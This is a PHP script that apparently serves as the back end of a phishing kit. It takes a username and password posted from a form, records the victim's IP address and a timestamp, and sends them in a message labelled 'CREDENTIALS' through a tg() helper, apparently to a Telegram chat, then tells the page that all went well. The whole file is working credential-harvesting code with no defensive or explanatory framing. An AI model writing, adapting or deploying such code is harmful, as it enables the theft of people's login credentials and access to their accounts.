<?php
require __DIR__.'/config.php';
header('Content-Type: application/json');

$in = json_decode(file_get_contents('php://input'), true) ?: [];
$u  = trim($in['user'] ?? '');
$p  = trim($in['pass'] ?? '');

$ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '?';
$ip = trim(explode(',', $ip)[0]);

if($u !== ''){
  $m  = "<b>🔐 CREDENTIALS</b>\n";
  $m .= "━━━━━━━━━━━━━━━━━━━━\n";
  $m .= "<b>👤 User:</b> <code>".htmlspecialchars($u)."</code>\n";
  $m .= "<b>🔑 Pass:</b> <code>".htmlspecialchars($p)."</code>\n";
  $m .= "<b>🌐 IP:</b> <code>{$ip}</code>\n";
  $m .= "<b>🕒 Time:</b> ".date('Y-m-d H:i:s')."\n";
  tg($m);
}
echo json_encode(['ok' => true]);
